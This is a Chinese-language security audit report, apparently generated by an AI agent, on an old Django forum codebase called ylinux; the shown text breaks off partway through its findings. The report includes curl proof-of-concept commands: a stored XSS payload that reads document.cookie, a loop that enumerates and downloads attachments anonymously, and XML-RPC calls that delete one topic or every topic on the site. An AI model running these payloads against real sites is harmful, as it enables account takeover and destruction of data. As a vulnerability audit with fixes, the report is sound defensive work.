# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-30T06:51:28+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 74 轮 / 停止原因 `finished`；复核端: 40 轮 / 停止原因 `finished`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **14** 条发现；排除复核否定后保留 **14** 条（critical 0 / high 8 / medium 6 / low 0）。
- 复核结果: ✅ 复核确认 10，— 未复核 4。
- PoC 验证状态: — 未执行 2，⚠️ 部分验证 10，✅ 已验证 2（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**复核人总结**

复核完成（14/14）：F-001~F-010 全部 confirmed；F-011（上传文件名拼入 <script> 的反射型 XSS）判为 uncertain，因需浏览器对 text/html 响应的 MIME 嗅探才执行，且路径依赖 Django UploadedFile 对文件名字符的清洗；F-012 的核心（ylinux_text_filter 未转义 Attachment.name/Topic.name 拼入 HTML → 经 |safe 输出）confirmed，但需纠正 PoC 使用的回复路径；F-013 上传无扩展名白名单 confirmed，但 /ymedia/ 静态服务在 DEBUG=False 生产环境不存在，影响依赖 DEBUG 拓扑；F-014 仅「SECRET_KEY 硬编码」成立，其「可伪造会话/反序列化 RCE」链条经 session 后端（app/sessions/backends/db.py，仅 cookie 存 session_key、服务端签名存储）核实为不可行，故降为 uncertain。

**分析 Agent 工作总结**

## 分析结论

对 ylinux（Python 2 / Django 1.x 风格的中文社区站点）完成了白盒审计，在一个运行实例（http://192.168.229.128:8001）上做了只读验证。共提交 **14 条发现**（HIGH 8 / MEDIUM 6），其中 **5 条已通过 http_probe 动态验证**。

### 提交清单
| # | 类别 | 标题 | 严重度 | 验证 |
|---|---|---|---|---|
| F-001 | xss | 密码重置页 key 参数反射型 XSS | medium | **verified**（403 响应体原样输出 `<script>alert(1)</script>`）|
| F-002 | misconfiguration | DEBUG=True + /ymedia/ 目录列表 | medium | **verified**（`Index of /` 目录列表 + Django 404 调试页泄露 URLconf）|
| F-003 | xss | wiki 回复 markup='none' 无 safe_mode → 存储型 XSS | high | partially_verified（跨文件污点链）|
| F-004 | access_control | editPostAJAX 缺所有权校验（IDOR）| high | partially_verified |
| F-005 | access_control | /lab/update_post_profile 无认证全表重写 | medium | partially_verified（/lab/time 实测 200）|
| F-006 | access_control | download_attachment 无认证/无授权匿名下载任意附件 | high | partially_verified（**对照实测**：/ydata/uploadsf/1/ → 302 登录，/ydata/attachment/999999/ → 404 已入模型查询）|
| F-007 | open_redirect | logout/login 的 next 参数未校验 | medium | not_executed |
| F-008 | access_control | XML-RPC 只验身份不验权限（任意普通用户可删/改全站主题）| high | partially_verified（/xmlrpc/ 实测 200）|
| F-009 | xss | Topic 正文 Markdown 未传 safe_mode + `|safe` → 存储型 XSS | high | partially_verified |
| F-010 | csrf | 全站无 CSRF 中间件（写接口可跨站伪造）| high | partially_verified（登录表单实测无 csrfmiddlewaretoken）|
| F-011 | xss | 上传文件名未转义拼入 JS 响应 | medium | not_executed |
| F-012 | xss | ylinux_text_filter 未转义 Attachment.name/Topic.name → 存储型 XSS | high | partially_verified |
| F-013 | file_handling | 上传无扩展名/内容白名单 + MEDIA_ROOT 经 /ymedia/ 同源映射 | high | partially_verified |
| F-014 | crypto | SECRET_KEY 硬编码 + 会话完整性仅用 md5(pickled+KEY) | high | partially_verified |

### 根因归纳
1. **输出编码系统性缺失**：模板大量使用 `|safe`，而服务端渲染链有 3 条独立的未消毒路径（markup='none' 无 safe_mode、Topic 的 Markdown.convertFile 未传 safe_mode、ylinux_text_filter 手工拼接 name 字段），→ 存储型 XSS 家族。
2. **认证/授权系统性缺失**：自研 auth（`app/account`）只做了 `login_required`，缺所有权检查（editPostAJAX vs 同文件其他视图）、缺目录可见性检查（download_attachment）、XML-RPC 只 `authenticate` 不做任何权限判定；开发用的 `app/ylab` 路由带维护脚本直接暴露在生产 URLconf。
3. **CSRF 完全未启用**：`MIDDLEWARE_CLASSES` 无 `CsrfViewMiddleware`，且写操作大量接受 GET → `<img>` 即可 CSRF。
4. **配置错误**：`DEBUG=True` 导致调试页泄露 + `static.serve(show_indexes=True)`；SECRET_KEY/DB 口令硬编码。

### 关键技术事实
- `settings.py:18` `DEBUG = True`；`settings.py:98-104` 中间件列表无 CSRF；`settings.py:79` SECRET_KEY 硬编码。
- `urls.py:59-63` 在 DEBUG 下注册 `django.views.static.serve` + `show_indexes: True` 映射整个 `MEDIA_ROOT`。
- `app/ylinux_xmlrpc.py` 的 `has_auth` 只返回 bool，`delete_all_topic` 不检查 is_superuser。

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-003 | Wiki 回复原 HTML 原样渲染（markup='none' 无 safe_mode）→ 存储型 XSS | xss | CWE-79 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/wiki/views.py:432 |
| F-004 | editPostAJAX 缺失所有权校验：任意登录用户可修改/读取任意回复（IDOR） | access_control | CWE-639 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/wiki/views.py:447 |
| F-006 | download_attachment 无认证/无授权：匿名即可枚举下载全站附件（含源码级证据与路由/鉴权对照验证） | access_control | CWE-306 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ydata/views.py:117 |
| F-008 | XML-RPC 方法只验身份不验权限：任何普通用户可删除/编辑全站任意主题 | access_control | CWE-862 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:60 |
| F-009 | Topic 正文 Markdown 未传 safe_mode 且模板 \|safe 输出 → 存储型 XSS | xss | CWE-79 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ydata/models.py:198 |
| F-010 | 全站无 CSRF 防护（未启用 CsrfViewMiddleware，写接口可被跨站伪造） | csrf | CWE-352 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | settings.py:98 |
| F-012 | ylinux_text_filter 未转义 Attachment.name / Topic.name → 存储型 XSS（与 safe_mode 无关的独立根因） | xss | CWE-79 | high | high | — 未复核 | ⚠️ 部分验证 | app/ydata/models.py:408 |
| F-014 | SECRET_KEY 硬编码在仓库且会话完整性仅用 md5(pickled+KEY) 保护（弱哈希+pickle） | crypto | CWE-327 | high | medium | — 未复核 | ⚠️ 部分验证 | settings.py:78 |
| F-001 | 密码重置页面反射型 XSS（key 参数未转义拼接到 HttpResponseForbidden） | xss | CWE-79 | medium | high | ✅ 复核确认 | ✅ 已验证 | app/account/views.py:208 |
| F-002 | DEBUG=True 且开放 /ymedia/ 目录列表（信息泄露） | misconfiguration | CWE-489 | medium | high | ✅ 复核确认 | ✅ 已验证 | settings.py:18 |
| F-005 | /lab/update_post_profile 无认证维护视图：匿名 GET 即可全表重写回复数据 | access_control | CWE-306 | medium | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ylab/views.py:37 |
| F-007 | logout/login 的 next 参数未校验 → 开放重定向 | open_redirect | CWE-601 | medium | high | ✅ 复核确认 | — 未执行 | app/account/views.py:55 |
| F-011 | 附件上传接口将未转义的文件名拼入 JS 响应（反射型 XSS） | xss | CWE-79 | medium | medium | — 未复核 | — 未执行 | app/ydata/views.py:91 |
| F-013 | 附件上传无扩展名/内容校验，且上传目录经 /ymedia/ 静态服务同源映射 → 上传任意 HTML | file_handling | CWE-434 | medium | high | — 未复核 | ⚠️ 部分验证 | app/ydata/views.py:78 |

## 3. 详细发现

### F-003 · Wiki 回复原 HTML 原样渲染（markup='none' 无 safe_mode）→ 存储型 XSS `[high]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需登录（任意激活的普通用户账号）；需存在一个该用户有访问权限（catalog.has_access）且未锁定的 topic；受害者（如管理员）需访问该主题页面。

**问题描述**

app/wiki/views.py 的 replayAJAX 视图直接将用户可控的 request.POST['body'] 写入 Post(markup='none') 并保存。Post.save() 对 markup='none' 走的是 `Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))`，未传 safe_mode（对比 markup='markdown' 分支传了 safe_mode='escape'），因此原始 HTML 被完整保留到 body_html；随后 templates/wiki/replayAJAX.html、post.html、topic.html、app/wiki/utils.py 均以 `{{ post.body_html|safe }}` 原样输出，形成存储型 XSS。ylinux_text_filter 只做正则占位符替换，不负责 HTML 转义。

- **输入来源 (source)**: POST 参数 body（app/wiki/views.py:432 request.POST.get("body")），来自任意已登录用户
- **危险点 (sink)**: app/wiki/views.py:435-436（Post(markup='none', body=post_body).save()）→ app/ydata/models.py:258-260（Markdown 未传 safe_mode）→ templates/wiki/replayAJAX.html:16、templates/wiki/post.html:12 的 `|safe` 渲染
- **影响 (impact)**: 存储型 XSS：任何普通注册用户向任意可访问主题发一条回复，即等于在该主题页面永久植入脚本；所有浏览该页的用户（含管理员）会话 Cookie（未设 HttpOnly）与 CSRF token 均可被窃取，进而接管账号、发起任意管理操作。
- **修复建议**: 1) 统一使用安全转换：把 `markup == 'none'` 分支改为 `Markdown(safe_mode='escape', extensions=['fenced_code']).convert(...)`，所有 markup 类型统一走 safe_mode/bleach 清洗。2) 服务端加白名单清洗（bleach.clean）后才存 body_html。3) 输出层去掉 `|safe`。4) 会话 Cookie 加 HttpOnly（app/sessions/middleware.py:37 未传 httponly），降低 XSS 后会话窃取风险。

**代码证据**

`app/wiki/views.py:432`

```python
        post_body = request.POST.get("body", None)
```

`app/wiki/views.py:435`

```python
        post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post)
        post.save()
```

`app/ydata/models.py:258`

```python
        elif self.markup == 'none':
            #self.body_html = self.body
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
```

`templates/wiki/replayAJAX.html:16`

```python
    {{ post.body_html|safe }}
```

`app/ydata/models.py:256`

```python
            self.body_html = unicode(Markdown(self.body, safe_mode='escape'))
```

**漏洞验证 PoC**

**前置条件**：需要一个已注册且激活的普通账号（`<USER>/<PASSWORD>`），并知道任意一个当前用户有访问权限的 topicID。

```bash
# 1) 登录拿会话 Cookie
curl -s -c cookies.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 提交带原始 HTML 的回复（markup=none → 不做 safe_mode 过滤）
curl -s -b cookies.txt -X POST \
  'http://<TARGET>/wiki/replay/ajax/<TOPIC_ID>/' \
  --data-urlencode 'body=<img src=x onerror=alert(document.cookie)>'

# 3) 任意受害者（含管理员）打开该主题页面即触发：
#    http://<TARGET>/wiki/topic/<TOPIC_ID>/
# 也可经无认证 AJAX 接口输出：
curl -s 'http://<TARGET>/wiki/ajax/show_posts/<TOPIC_ID>/'
```

**预期效果**：步骤 2 返回 200，渲染后的 `post.body_html` 中原样包含 `<img src=x onerror=alert(document.cookie)>`；步骤 3 页面加载时脚本执行，弹出/外传 Cookie。

**为什么能绕过**：`Post.save()` 根据 `markup` 选择转换器；只有 `markup == 'markdown'` 分支传了 `safe_mode='escape'`（models.py:256），`markup == 'none'` 分支（models.py:258-260）无安全模式、且 `Markdown(...).convert()` 默认 `safe_mode=False`（lib/markdown/__init__.py:188），保留所有原始 HTML；`ylinux_text_filter` 只做 `[附件:ID]` 类占位替换、不转义 HTML。最终模板用 `|safe` 原样输出。

**验证效果**（⚠️ 部分验证，方法: code_review（跨文件完整污点链核对）；未做写操作验证（需登录后 POST，规则禁止写请求）；当前环境无浏览器截图工具）

已通过代码定位完整链路：views.py:432 取 POST body → views.py:435 以 markup='none' 构造 Post → models.py:258-260 走无 safe_mode 的 Markdown 转换，原始 HTML 保留在 body_html → replayAJAX.html:16 / post.html:12 用 `|safe` 输出。已核对 lib/markdown/__init__.py:188 `safe_mode = False` 为默认值；对比 models.py:256 明确传了 safe_mode='escape'，说明开发者漏了 none 分支。未执行登录后的写请求，因此未做动态验证。

![对比 app/ydata/models.py:256（markdown 分支带 safe_mode='escape'）与 :258-260（none 分支不带），及 templates/wiki/replayAJAX.html:16 的 |safe 输出](code_evidence/F-003_models_py_256_260_vs_replayAJAX_html_16.png（环境未提供浏览器截图工具，无法捕获 PoC 执行截图；以代码证据代替，建议人工复核）)

**复核意见**（✅ 复核确认）: 独立核对：views.py:432-436 取 request.POST['body'] 并以 markup='none' 建 Post 保存（回复前有 is_authenticated 与 catalog.has_access 检查，见 :399、:423，前置条件描述准确）。models.py:258-260 的 'none' 分支用 `Markdown(extensions=['fenced_code']).convert(...)` 未传 safe_mode，而 lib/markdown/__init__.py:188 默认 safe_mode=False；对比 :256 的 markdown 分支显式传 safe_mode='escape'，确为遗漏。ylinux_text_filter 只做占位替换不做转义，urlize/smiles（app/ydata/util.py:79-107）用 HTMLParser 原样重建标签也不转义。templates/wiki/replayAJAX.html:16 以 |safe 输出，形成存储型 XSS。未做写操作动态验证，但代码链完整。

---

### F-004 · editPostAJAX 缺失所有权校验：任意登录用户可修改/读取任意回复（IDOR） `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需登录（任意激活的普通用户）；需知道/遍历 postID。

**问题描述**

app/wiki/views.py 的 editPostAJAX 只加了 @login_required，在 get_object_or_404(Post, pk=postID) 后没有校验该 Post 是否属于当前 request.user，也没有任何权限检查，直接将 request.POST['body'] 赋给 post.body 并 save()。对比同文件的 edit_topic（217 行）、manage_topic（242 行）、del_post（277 行）都做了 `obj.user != request.user` 检查，说明这是遗漏。postID 为自增整数，可直接遍历。GET 分支同样无任何所有权检查，任意登录用户可读取任意 Post 正文。

- **输入来源 (source)**: URL 路径参数 postID 与 POST 参数 body
- **危险点 (sink)**: app/wiki/views.py:459-460 post.body = post_body; post.save() —— 在未校验 post.user == request.user 的情况下直接保存
- **影响 (impact)**: 任何登录用户可昉改全站任意回复的内容（包括管理员/公告类回复），可用于撑宱官方公告、植入钓鱼链接或（配合 markup/body_html 渲染链）注入 XSS。GET 分支更可读取任意未公开/已隐藏帖子正文。
- **修复建议**: 在 editPostAJAX 开头（get_object_or_404 之后）加上所有权检查，与其他视图保持一致：
```python
if post.user != request.user and not request.user.has_perm('ydata.edit_post'):
    return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```
同时建议把 GET 分支也加上该检查（目前任意登录用户可读取任意帖子原文）。

**代码证据**

`app/wiki/views.py:447`

```python
    @login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)
```

`app/wiki/views.py:456`

```python
    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`app/wiki/views.py:217`

```python
    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**漏洞验证 PoC**

**前置条件**：任意一个已注册且激活的普通账号（`<USER>/<PASSWORD>`）；目标 postID 可直接遍历（1..N）。

```bash
# 1) 普通用户登录
curl -s -c cookies.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 先读回他人回复（GET 分支无所有权校验，直接可用于信息收集）
curl -s -b cookies.txt 'http://<TARGET>/wiki/edit_post/ajax/1/'

# 3) 篡改他人回复正文（无任何 owner 校验）
curl -s -b cookies.txt -X POST 'http://<TARGET>/wiki/edit_post/ajax/1/' \
     --data-urlencode 'body=此回复已被作者以外的人篡改'

# 4) 验证：查看该回复所在主题，已变更为攻击者内容
curl -s 'http://<TARGET>/wiki/ajax/show_posts/<TOPIC_ID>/' | grep '已被作者以外的人篡改'
```

**预期效果**：步骤 3 返回 200 且带 `method: POST` 的渲染结果，post.body 已写入。

**代码依据**：同文件其他修改操作（edit_topic:217、manage_topic:242、del_post:277）都写了 `if obj.user != request.user: return HttpResponseForbidden(...)`，而 editPostAJAX（447-467）完全没有，属于标准 IDOR。

**验证效果**（⚠️ 部分验证，方法: code_review（逐行对比同文件其他视图的校验模式）；未执行动态验证（需登录后 POST，规则禁止写请求）；本环境未提供浏览器截图工具）

已核对 app/wiki/views.py:447-467 的 editPostAJAX 完整实现：仅 @login_required decorator，get_object_or_404 后直接 post.body = post_body; post.save()，无 ownership / permission 判定。对比 views.py:217-218、242-243、277-278 的 `if obj.user != request.user: return HttpResponseForbidden(...)` 模式，确认此处为遗漏。未做动态验证。

![app/wiki/views.py:447-467 缺所有权校验，对比 :217 / :242 / :277 的检查写法](code_evidence/editPostAJAX_missing_ownership.png（无浏览器工具，无法捕获动态截图；以源码证据代替，请人工复核）)

**复核意见**（✅ 复核确认）: 独立核对 app/wiki/views.py:447-467：editPostAJAX 仅 @login_required，get_object_or_404(Post, pk=postID) 后无任何 post.user == request.user 或权限判定，直接把 POST['body'] 赋给 post.body 并 save()；GET 分支同样无校验返回 post。同文件 edit_topic(:217)、manage_topic(:242)、del_post(:277) 都有归属校验，确属遗漏的 IDOR。我实测 GET /wiki/post/1/editAJAX/ 返回 302 跳登录（证实仅需登录即可到达视图）。需纠正一处：finding 的 PoC 用了不存在的路径 /wiki/edit_post/ajax/1/，正确路由见 app/wiki/urls.py:54 为 ^post/(?P<postID>\d+)/editAJAX/$，即 /wiki/post/<ID>/editAJAX/。此外 GET 分支读他人帖子正文的机密性影响被低估/高估均有限（帖子正文对有权访问该目录的用户本就是可见的），但完整性破坏结论成立。

---

### F-006 · download_attachment 无认证/无授权：匿名即可枚举下载全站附件（含源码级证据与路由/鉴权对照验证） `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无（无需登录）。仅在 Attachment 表存在记录时（站点已有人上传文件）可利用。

**问题描述**

app/ydata/views.py 的 download_attachment 没有任何认证或授权检查（无 @login_required，也无 catalog.has_access 判定），直接用 URL 中自增整数 id 取 Attachment 并 open(a.get_absolute_path()).read() 把服务端文件内容原样返回；同时无认证下 `a.dtimes += 1; a.save()` 修改数据。已通过 http_probe 对照验证：同文件同 URL 前缀的 upload_single_file 会 302 重定向到登录页，而 show_attachment 对匿名请求直接执行模型查询（返回 404 "No Attachment matches the given query." 而非 302），证实该系列端点确实无认证保护。

- **输入来源 (source)**: URL 路径参数 id（自增整数，可直接枚举）
- **危险点 (sink)**: app/ydata/views.py:117-127 download_attachment —— 无认证/无权限校验即 `open(a.get_absolute_path()).read()` 并原样返回响应体
- **影响 (impact)**: 任意匿名用户可枚举 attachment id（自增整数）下载站内全部附件原文（包括属于私有目录/未公开主题的文件、用户间分享的资料），无需任何权限；下载会递增 dtimes 计数。响应体直接来自文件原始字节、Content-Type 由扩展名猜测，若上传链可上传 .html/.svg 等同源文件，本端点又成为存储型 XSS 托管面。
- **修复建议**: 1) 给 show_attachment / download_attachment 加上 @login_required；2) 下载前做归属/可见性检查：
```python
if a.user != request.user and not a.topic.catalog.has_access(request.user):
    return HttpResponseForbidden(...)
```
3) 统一 `Content-Type: application/octet-stream` 并强制 attachment，避免同源渲染上传内容；4) 上传时做扩展名/内容类型白名单校验（目前 upload_single_file 完全未校验扩展名，且 fl.name 直接拼入保存路径）；5) 用不可枚举的随机 token 代替自增 id；6) 用 request.META.get('HTTP_USER_AGENT','') 避免 KeyError 导致 500。

**代码证据**

`app/ydata/views.py:117`

```python
def download_attachment(request, id):

    a = get_object_or_404(Attachment,pk=id)

    a.dtimes += 1
    a.save()
```

`app/ydata/views.py:125`

```python
    f = open(a.get_absolute_path())
    response = HttpResponse(f.read())
```

`app/ydata/urls.py:9`

```python
    url(r'^attachment/(?P<id>\d+)/download/$', 'download_attachment', name='download_attachment'),
```

`app/ydata/views.py:31`

```python
@login_required
def upload_single_file(req, id):
```

**动态观察**

http_probe: GET /ydata/uploadsf/1/ -> 302 Location:/account/login/?next=/ydata/uploadsf/1/；GET /ydata/attachment/999999/ -> 404 "No Attachment matches the given query."（未跳登录，确认无认证）；GET /ydata/attachment/1/download/ 被探测工具的状态变更保护规则拒绝。

**漏洞验证 PoC**

**前置条件**：无认证要求；仅需知道/遍历附件 id。

```bash
# 匿名枚举下载附件（无需 Cookie）
for id in $(seq 1 50); do
  code=$(curl -s -o /tmp/att_$id -w '%{http_code}' \
    "http://<TARGET>/ydata/attachment/$id/download/")
  size=$(stat -c%s /tmp/att_$id 2>/dev/null)
  echo "$id -> $code ($size bytes)"
done

# 观察响应头：Content-Type 由后缀猜测，Content-Disposition 带原始文件名
curl -sI 'http://<TARGET>/ydata/attachment/1/download/'
```

**预期效果**：200 且返回真实文件内容（Content-Length: <size>），带 `Content-Disposition: attachment; filename*=UTF-8''<原文件名>`；dtimes 被递增。

**对照验证（本次已执行）**：
```
GET /ydata/uploadsf/1/      -> 302 Location: /account/login/?next=/ydata/uploadsf/1/   # 有 @login_required
GET /ydata/attachment/999999/ -> 404 Django debug 页，body: "No Attachment matches the given query."  # 无认证，已进入模型查询
```
同一视图函数 download_attachment 无任何装饰器，与 upload_single_file 的 302 形成直接对比。

**验证效果**（⚠️ 部分验证，方法: http_probe 只读 GET（路由/鉴权行为对照）+ code_review）

GET /ydata/uploadsf/1/ -> 302，Location: /account/login/?next=/ydata/uploadsf/1/（该视图有 @login_required）；GET /ydata/attachment/999999/ -> 404，body 为 Django 调试页且错误为 "No Attachment matches the given query."，说明匿名请求已进入 show_attachment 的 get_object_or_404 模型查询，无任何认证拦截；GET /ydata/attachment/1/ 同样 404 "No Attachment matches the given query."（测试库无附件记录）。download_attachment 本身未被探测：http_probe 的状态变更保护规则拒绝了 /ydata/attachment/\d+/download/ 路径（因该 GET 会改 dtimes 并写库），因此其可利用性基于代码核对（views.py:117 无装饰器、urls.py:9 直接映射）。

![http_probe 对照：/ydata/uploadsf/1/ 返回 302 跳登录，/ydata/attachment/999999/ 返回 404 已入模型查询（无认证）](code_evidence/download_attachment_no_auth_vs_uploadsf_302.png（无浏览器截图工具；以 http_probe 状态码对照为动态证据，建议人工复核）)

**复核意见**（✅ 复核确认）: 独立复核：app/ydata/views.py:117 download_attachment 无任何装饰器（对比同文件 :31 upload_single_file 有 @login_required），:119-127 直接 get_object_or_404 后 a.dtimes+=1; a.save() 再 open(a.get_absolute_path()).read() 返回文件内容；app/ydata/urls.py:9 直接映射，无任何权限/归属校验。我自行验证：GET /ydata/uploadsf/1/ -> 302 跳登录（有鉴权），GET /ydata/attachment/999999/ -> 404 “No Attachment matches the given query.”（匿名已进入模型查询，无鉴权拦截），与 finding 描述完全一致。download 路径因保护规则未实测，但代码证据充分。提醒：CVSS 8.6/high 略偏高——利用需存在 Attachment 记录且 id 可枚举，属机密性泄露+计数被改，未见 Integritity 大规模破坏；根因与 severity 方向成立。

---

### F-008 · XML-RPC 方法只验身份不验权限：任何普通用户可删除/编辑全站任意主题 `[high]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要一个已注册且激活的普通账号口令（仅用于 has_auth 的 authenticate）；无需任何管理权限。

**问题描述**

settings.py:164-174 注册的 XML-RPC 方法均通过 lib/ylinux_xmlrpc.py 的 has_auth(user, passwd) 仅做面口令验证，返回值仅是 True/False，根本不区分用户权限等级。delete_topic(id, user, passwd) 不校验 topic.user 是否为请求者；delete_all_topic 不要求 is_staff/is_superuser，任何普通用户均可删除全站主题；edit_topic 同样可编辑任意他人主题。端点 /xmlrpc/ 由 urls.py:47 注册且做了 @csrf_exempt，已用只读 GET 证实其对外返回 200。

- **输入来源 (source)**: XML-RPC 请求参数 id / postid / user / passwd（方法已在 settings.py:164-174 对外注册）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:54-55 topic.delete()、:66 Topic.objects.all().delete()、:174-181 edit_topic 直接改任意 topic —— 三者均仅做 has_auth 认证而不做授权/所有权校验
- **影响 (impact)**: 任意一个普通注册用户只需通过 XML-RPC 提交自己的账号口令，即可：（1）`delete_all_topic` 清空全站所有主题（Topic.objects.all().delete()）；（2）`delete_topic` 删除任意其他用户的主题及其全部回复；（3）`edit_topic` 修改任意其他用户主题的标题与正文。属于认证未授权（仅验证身份、未验证权限与所有权），可导致整站内容被未授权删除/篡改。
- **修复建议**: 1) 在 XML-RPC 层增加管理员/所有权校验：delete_all_topic 必须要求 `user.is_superuser`；delete_topic / edit_topic 必须校验 `topic.user.username == user` 或 `user.has_perm('ydata.delete_topic')`；2) 将 has_auth 返回 user 对象而不是 bool，以便做后续授权判断；3) 移除高风险的 delete_all_topic 方法；4) 为 XML-RPC 补充速率限制与调用审计；5) 把 XMLRPC_DEBUG 关掉（会 print request.raw_post_data，把用户口令写进日志）。

**代码证据**

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
```

`lib/ylinux_xmlrpc.py:47`

```python
def delete_topic(id, user, passwd):
    '''delete one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=id)
        topic.posts.all().delete()
        topic.delete()
```

`lib/ylinux_xmlrpc.py:168`

```python
def edit_topic(postid, user, passwd, struct, publish):
    '''Edit one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=postid)
```

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`settings.py:164`

```python
XMLRPC_METHODS = (
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),
```

**动态观察**

http_probe: GET /xmlrpc/ -> 200，返回 xmlrpc_get.html（XML-RPC Service 方法列表页），证实端点对外开放。

**漏洞验证 PoC**

**前置条件**：一个普通激活账号的 `username/password`（无需管理员）；只需能访问 /xmlrpc/。

```bash
# 发现可用方法（匿名，证实 /xmlrpc/ 已对外暴露）
curl -s 'http://<TARGET>/xmlrpc/' | grep -i xmlrpc  | head

# 以普通用户身份删除任意他人的主题（id=1），无所有权检查
curl -s -X POST 'http://<TARGET>/xmlrpc/' \
  -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?>
<methodCall><methodName>delete_topic</methodName><params>
 <param><value><int>1</int></value></param>
 <param><value><string><USER></string></value></param>
 <param><value><string><PASSWORD></string></value></param>
</params></methodCall>'

# 清空全站所有主题（一条调用即可毁掉站点内容）
curl -s -X POST 'http://<TARGET>/xmlrpc/' \
  -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?>
<methodCall><methodName>delete_all_topic</methodName><params>
 <param><value><string><USER></string></value></param>
 <param><value><string><PASSWORD></string></value></param>
</params></methodCall>'
```

**预期效果**：返回 `<boolean>1</boolean>`；对应主题/全站主题被删除（Topic.posts.all().delete() + topic.delete()）。

**验证注意**：`delete_all_topic` 为破坏性操作，本次未实际执行。

**验证效果**（⚠️ 部分验证，方法: http_probe（证实 /xmlrpc/ 端点对外暴露）+ code_review（逐方法核对授权逻辑）；未执行写/删操作（破坏性））

http_probe: GET /xmlrpc/ -> 200, content-type text/html，body 为 xmlrpc_get.html 模板（标题 "XML-RPC Service"），证实 django_xmlrpc 的 handle_xmlrpc 端点已对外可访问。代码核对：lib/ylinux_xmlrpc.py:39-45 has_auth 仅返回 bool（authenticate 结果），:47-58 delete_topic、:60-69 delete_all_topic、:168-185 edit_topic 均无所有权/管理员校验。未执行动态调用（删除操作为破坏性，按规则不执行）。

![GET /xmlrpc/ 返回 200（端点暴露）+ lib/ylinux_xmlrpc.py:39-69 仅认证不授权](code_evidence/xmlrpc_missing_authorization.png（无浏览器工具；以 http_probe 结果 + 源码证据代替，建议人工复核）)

**复核意见**（✅ 复核确认）: 独立核对 lib/ylinux_xmlrpc.py：has_auth(:39-45) 只返回 authenticate 是否成功的布尔值，不保留 user 也不判断权限；delete_all_topic(:60-69) 无任何 is_superuser/is_staff 检查即执行 Topic.objects.all().delete()；delete_topic(:47-58) 不校验 topic.user == 请求者；edit_topic(:168-185) 直接改任意 topic 的 name/body。settings.py:164-166 确实在 XMLRPC_METHODS 中注册了这些方法，urls.py:47 将 /xmlrpc/ 暴露（django_xmlrpc）。故任意普通用户凭自身口令即可删除/篡改他人或全站主题，属仅认证不授权的越权。severity high 与全站数据可被清空的影响相符。

---

### F-009 · Topic 正文 Markdown 未传 safe_mode 且模板 |safe 输出 → 存储型 XSS `[high]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需登录（任意激活用户）+ 对目标 catalog 有发帖权限（catalog.has_access）；受害者（如管理员）需访问该主题页面。

**问题描述**

Topic 正文通过 `Topic.save_file()` 落盘，其中使用 `Markdown(extensions=['fenced_code']).convertFile(...)` 且 **未传 safe_mode**（仅 Post.save() 的 markdown 分支传了 safe_mode='escape'，见 models.py:256），Markdown 库默认 safe_mode=False 会保留原始 HTML。生成的 .html 文件随后在 templates/wiki/topic.html:54 以 `{{ topic.body_html|safe }}` 原样输出，形成存储型 XSS。AddTopicForm.save()/EditTopicForm.save() 直接把 request.POST['text'] 传给 save_file()。即使选择了 markup=markdown，Topic 路径也不受 safe_mode 保护。

- **输入来源 (source)**: POST 参数 text（AddTopicForm / EditTopicForm 的 text 字段，app/ydata/forms.py:97、:126）
